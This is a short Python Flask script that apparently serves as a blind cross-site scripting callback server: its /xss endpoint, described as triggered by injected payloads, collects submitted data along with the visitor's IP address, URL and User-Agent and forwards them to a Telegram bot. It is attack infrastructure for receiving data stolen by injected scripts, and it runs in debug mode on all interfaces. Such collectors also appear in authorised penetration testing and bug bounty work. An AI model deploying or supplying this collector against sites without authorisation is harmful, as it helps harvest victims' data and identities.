from flask import Flask, request
import requests

app = Flask(__name__)

# ==========================
# Telegram credentials
# ==========================
TELEGRAM_BOT_TOKEN = "YOUR_BOT_TOKEN"
TELEGRAM_CHAT_ID = "YOUR_CHAT_ID"

def send_telegram_alert(data):
    """Send an alert to Telegram when XSS is detected."""
    ip = request.remote_addr
    full_url = request.url
    user_agent = request.headers.get("User-Agent", "Unknown")

    message = f"""🚨 XSS Alert Detected!

🔹 IP: {ip}
🔹 URL: {full_url}
🔹 Data: {data}
🔹 User-Agent: {user_agent}
"""
    url = f"https://api.telegram.org/bot{TELEGRAM_BOT_TOKEN}/sendMessage"
    requests.post(url, data={"chat_id": TELEGRAM_CHAT_ID, "text": message})

# ==========================
# Routes
# ==========================
@app.route("/xss", methods=["GET", "POST"])
def catch_xss():
    """Endpoint that gets triggered by injected payloads."""
    if request.method == "POST":
        data = request.form.to_dict()
    else:
        data = request.args.to_dict()

    send_telegram_alert(data)
    return "XSS Notification Sent.\n"

# ==========================
# Entrypoint
# ==========================
if __name__ == "__main__":
    # Bind to all interfaces so it works anywhere
    app.run(host="0.0.0.0", port=5000, debug=True)
